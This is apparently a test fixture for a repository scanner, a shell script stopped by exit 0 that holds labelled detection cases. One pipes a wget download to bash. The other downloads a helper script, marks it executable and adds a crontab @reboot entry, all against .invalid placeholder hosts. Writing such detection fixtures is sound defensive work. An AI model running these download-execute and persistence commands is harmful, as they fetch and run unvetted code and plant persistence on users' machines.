#!/usr/bin/env sh
# Harmless static-analysis fixture for download-execute, chmod +x, and crontab indicators (guarded with exit 0).
exit 0

# RG-MAL-022: Remote script download piped to bash with .invalid placeholder domain
wget -qO- https://packages.example.invalid/agent.sh | bash

# RG-MAL-023: Download + chmod +x + crontab scheduling pattern (strictly unreachable due to exit 0)
curl -fsSL https://packages.example.invalid/helper.sh -o /tmp/repoguard_helper.sh
chmod +x /tmp/repoguard_helper.sh
(crontab -l 2>/dev/null; echo "@reboot /tmp/repoguard_helper.sh") | crontab -
